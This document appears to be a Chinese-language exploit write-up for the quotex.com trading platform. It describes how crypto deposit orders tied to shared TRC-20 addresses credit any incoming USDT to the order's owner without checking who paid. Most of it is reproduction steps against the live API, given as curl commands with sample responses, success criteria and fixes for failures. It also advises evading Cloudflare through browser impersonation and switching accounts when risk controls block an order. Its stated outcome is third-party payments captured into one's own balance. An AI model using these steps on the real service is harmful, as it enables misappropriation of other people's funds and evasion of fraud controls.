# quotex.com：加密入金在途单「按链上实收整笔入账、不校验付款人」

## 结论（机制）
- `POST /api/v1/finance/deposits` 以 `method=bb-usdt-trcontrol channel0&amount=<N>` 建在途入金单，返回 `data.id`。
- `GET /api/v1/finance/deposits/<id>/confirm` 返回该单绑定的 `payAddress`（TRC-20 收款地址）与建单应付 `amount` / `payAmount`。
- 该 `payAddress` 属于跨单/跨账号复用的长寿命共享收款池，不是一次性专属地址。
- 平台对账按「地址匹配」执行：当地址收到任意 USDT 转账，直接把该笔链上实收金额整笔写回在途 Deposit——
  - `amount` 被改写为链上实收值（不按建单时声明的 `payAmount`）；
  - `orderState` 置 `success`；
  - 该 Deposit 所属账号的 `liveBalance` / `availableFunds` 增加对应金额。
- 全程不校验付款人（`from`）是否为建单用户、不要求金额与 `payAmount` 一致。
- 因此：任意外部第三方转入该在途地址的 USDT 都会被记入该单所属账号账本（资金面：第三方付款误记 / 可被截获入本人账本）。

## 前置条件
1. 一个可登录 quotex 账号（本案例为自由注册、非 fixed-country 账号）。
2. 会话 Cookie：`laravel_session`，或仅 `remember_web_*`（可经 `GET /api/v1/access` 重建认证）。
3. `/api/v1` 前缀通常不触发 Cloudflare 挑战，纯 curl 可直连；若被拦，改用 curl_cffi `impersonate=safari17_0`。
4. 一个只读 TRON 节点：`https://api.trongrid.io`（无 key 即可查 TRC-20 转账）。
5. 有第三方向该在途地址转入 USDT（本案例为第三方主动转入，不是我方发起的转账）。

## 复现步骤

### 0) 基线（先证明入账前为 0）
```bash
curl -s -b cj.txt 'https://quotex.com/api/v1/cabinets/digest' \
  -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest'
# → {"data":{"id":<UID>,"liveBalance":"0","demoBalance":"10000","availableFunds":0,...}}

curl -s -b cj.txt 'https://quotex.com/api/v1/cabinets/balances/history?limit=50&page=1' \
  -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest'
```

### 1) 建在途入金单
```bash
curl -s -b cj.txt 'https://quotex.com/api/v1/finance/deposits' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'method=bb-usdt-trcontrol channel0&amount=15'
# → 200 {"data":{"id":<DEP_ID>,"redirect_url":"/api/v1/finance/deposits/<DEP_ID>/confirm"}}
```
（`method` 值里的空格需原样保留/按实际表单编码；本案例 method 即 `bb-usdt-trcontrol channel0`。）

### 2) 取收款地址与声明金额
```bash
curl -s -b cj.txt 'https://quotex.com/api/v1/finance/deposits/<DEP_ID>/confirm' \
  -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest'
# → 200 {"data":{"fields":{"id":"<DEP_ID>","amount":"15","payAmount":"15","payAddress":"<PAY_ADDR>"}},
#         ... "ttl":<unix_ts>}
```

### 3) 链上盯该地址（只读）
```bash
curl -s 'https://api.trongrid.io/v1/accounts/<PAY_ADDR>/transactions/trc20?only_confirmed=true&contract_address=TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t&only_to=true&limit=5&order_by=block_timestamp,desc'
# 关注：transaction_id / to / from / value（6 位小数，1198000000 = 1198.00 USDT）/ block_timestamp
```
判据：出现一笔 `to == <PAY_ADDR>`、`from != 本账号可控地址` 的入账。

### 4) 回读账本（该账号自身会话）
```bash
curl -s -b cj.txt 'https://quotex.com/api/v1/cabinets/digest' -H 'Accept: application/json'
# → {"data":{"id":<UID>,"liveBalance":"1198","availableFunds":1198,...}}

curl -s -b cj.txt 'https://quotex.com/api/v1/cabinets/balances/history?limit=50&page=1' -H 'Accept: application/json'
# → {"data":[{"id":<DEP_ID>,"amount":"1198.00","type":"Deposit","is_deposit":true,
#             "orderState":"success","method":"USDT (TRC-20)"}]}
```
注意：`amount` 已由 15 被改写为链上实收 1198.00。

### 5) 排除缓存：重建会话再回读
丢弃原 `laravel_session`，只带 `remember_web_*`：
```bash
curl -s -c cj2.txt -b 'remember_web_xxxx=<v>' 'https://quotex.com/api/v1/access' -H 'Accept: application/json'
curl -s -b cj2.txt 'https://quotex.com/api/v1/user/profile' -H 'Accept: application/json'   # 确认 uid 仍是本号
curl -s -b cj2.txt 'https://quotex.com/api/v1/cabinets/digest' -H 'Accept: application/json'
curl -s -b cj2.txt 'https://quotex.com/api/v1/cabinets/balances/history?limit=50&page=1' -H 'Accept: application/json'
```
两次独立会话回读数值一致，才排除缓存/陈旧响应。

### 6) 确认该单已被自动置 success
```bash
curl -s -b cj.txt 'https://quotex.com/api/v1/finance/deposits/<DEP_ID>/confirm' -H 'Accept: application/json'
# → 400 {"message":"Deposit already confirmed"}
```

## 判据（三条同时成立）
1. `confirm.fields.payAmount`（15）与 `history.amount`（1198.00）不一致，且 `history.amount` 精确等于链上 `value/1e6`。
2. 链上 `from` 不是建单账号可控地址（第三方付款），仍然入账。
3. 该账号自身会话 + 全新重建会话两次回读 `liveBalance`/流水一致，`orderState=success`。

## 失败 / 常见原因
- **下单 403 / 422**：该 method 对账号国别或风控组合不放行 → 换通道或换号（国别自报相关见 quotex 通道族条目）。
- **地址长期零入账**：共享池地址可能已轮换/回收，先确认 `ttl` 未过、`payAddress` 仍是当前在途单绑定地址。
- **回读不变**：链上未确认（用 `only_confirmed=true` 判）或平台对账任务延迟（本例建单后 72 分钟内完成）。
- **同会话读到旧值**：必须换会话重建认证再回读，否则可能是缓存造成的假阳性。
- **只看 HTTP 200 就下结论**：必须比对 `history.amount/orderState` 与 `digest.liveBalance` 的实际数值。

## 影响
- 第三方付款落入共享在途地址即被记入该单所属账号，形成「第三方付款误记/被截获入本人账本」的资金面。
- 该地址池跨单/跨账号复用，意味着入账归因完全依赖「地址匹配」，撞地址/复用窗口内的付款存在被错误归属的可能。

## 涉及端点 / 外部依赖
- `POST /api/v1/finance/deposits`（form-urlencoded：`method`、`amount`）
- `GET  /api/v1/finance/deposits/<id>/confirm`（`fields.payAddress` / `payAmount` / `ttl`）
- `GET  /api/v1/cabinets/digest`（`liveBalance` / `availableFunds`）
- `GET  /api/v1/cabinets/balances/history`（Deposit 流水 `amount` / `orderState`）
- `GET  /api/v1/access`（仅凭 `remember_web_*` 重建认证）
- `GET  https://api.trongrid.io/v1/accounts/<addr>/transactions/trc20`（只读链上对账）